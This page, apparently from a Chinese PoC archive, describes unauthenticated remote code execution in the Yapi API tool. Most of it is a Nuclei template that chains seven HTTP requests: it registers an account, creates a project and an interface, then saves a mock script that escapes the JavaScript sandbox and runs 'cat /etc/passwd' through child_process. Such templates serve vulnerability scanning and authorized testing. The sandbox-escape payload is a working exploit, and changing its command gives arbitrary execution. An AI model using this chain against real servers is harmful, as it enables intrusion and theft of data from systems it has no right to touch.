---
title: 'yapi-rce: Yapi - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: yapi-rce
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/yapi-rce.yaml
biupoc_url: https://poc.biu.life/ti/NYtUHs-1gkewvMpqc_OGlTlaYDc5v7Li3dMiKYw5WmcflqNGFe11nW-F5rvXv2_hVfNjcX9RJpKjINof
references:
- https://gist.github.com/pikpikcu/0145fb71203c8a3ad5c67b8aab47165b
- https://s4e.io/tools/yapi-remote-code-execution
- https://github.com/Esonhugh/yapi-rce-webshell
- https://blog.csdn.net/weixin_45694388/article/details/118601518
- https://zhuanlan.zhihu.com/p/712011115
- https://blog.hackall.cn/pentestvuln/761.html
- https://www.gksec.com/YAPI_Mock_RCE.html
- https://github.com/YMFE/yapi/issues/2229
---

# yapi-rce: Yapi - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NYtUHs-1gkewvMpqc_OGlTlaYDc5v7Li3dMiKYw5WmcflqNGFe11nW-F5rvXv2_hVfNjcX9RJpKjINof) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yapi-rce
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Yapi allows remote unauthenticated attackers to cause the product to execute arbitrary code.

## PoC

```yaml
id: yapi-rce

info:
  name: Yapi - Remote Code Execution
  author: pikpikcu
  severity: critical
  description: Yapi allows remote unauthenticated attackers to cause the product to execute arbitrary code.
  reference:
    - https://www.secpulse.com/archives/162502.html
    - https://gist.github.com/pikpikcu/0145fb71203c8a3ad5c67b8aab47165b
    - https://twitter.com/sec715/status/1415484190561161216
    - https://github.com/YMFE/yapi
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 7
  tags: yapi,rce,intrusive,vuln

http:
  - raw:
      - | # REQUEST 1
        POST /api/user/reg HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json;charset=UTF-8

        {"email":"{{randstr}}@interact.sh","password":"{{randstr}}","username":"{{randstr}}"}
      - | # REQUEST 2
        GET /api/group/list HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json, text/plain, */*
      - | # REQUEST 3
        POST /api/project/add HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json;charset=UTF-8

        {"name":"{{randstr}}","basepath":"","group_id":"{{group_id}}","icon":"code-o","color":"cyan","project_type":"private"}
      - | # REQUEST 4
        GET /api/project/get?id={{project_id}} HTTP/1.1
        Host: {{Hostname}}
      - | # REQUEST 5
        POST /api/interface/add HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json;charset=UTF-8

        {"method":"GET","catid":"{{project_id}}","title":"{{randstr_1}}","path":"/{{randstr_1}}","project_id":{{project_id}}}
      - | # REQUEST 6
        POST /api/plugin/advmock/save HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json;charset=UTF-8

        {"project_id":"{{project_id}}","interface_id":"{{interface_id}}","mock_script":"const sandbox = this\r\nconst ObjectConstructor = this.constructor\r\nconst FunctionConstructor = ObjectConstructor.constructor\r\nconst myfun = FunctionConstructor('return process')\r\nconst process = myfun()\r\nmockJson = process.mainModule.require(\"child_process\").execSync(\"cat /etc/passwd\").toString()","enable":true}
      - | # REQUEST 7
        GET /mock/{{project_id}}/{{randstr_1}} HTTP/1.1
        Host: {{Hostname}}

    extractors:
      - type: regex
        name: group_id
        group: 1
        internal: true
        part: body
        regex:
          - '"_id":([0-9]+),"group_name"'

      - type: regex
        name: interface_id
        group: 1
        internal: true
        part: body
        regex:
          - '"req_body_form":\[\],"_id":([0-9]+)'

      - type: regex
        name: project_id
        group: 1
        internal: true
        part: body
        regex:
          - '"tag":\[\],"_id":([0-9]+)'

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
        part: body

      - type: status
        status:
          - 200
# digest: 490a00463044022059d2862edc76722e354d3a77b190a976203b0a72dd21b9a73cf821c242afdb3c02204d9bfac1231ba411b873d063d76f2df53f81904dc0eba6e59424545cb8a5e86b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yapi-rce-yapi-remote-code-execution.yaml`](../../pocs/2025/2025_yapi-rce-yapi-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/yapi-rce.yaml
- https://gist.github.com/pikpikcu/0145fb71203c8a3ad5c67b8aab47165b
- https://s4e.io/tools/yapi-remote-code-execution
- https://github.com/Esonhugh/yapi-rce-webshell
- https://blog.csdn.net/weixin_45694388/article/details/118601518
- https://zhuanlan.zhihu.com/p/712011115
- https://blog.hackall.cn/pentestvuln/761.html
- https://www.gksec.com/YAPI_Mock_RCE.html
- https://github.com/YMFE/yapi/issues/2229
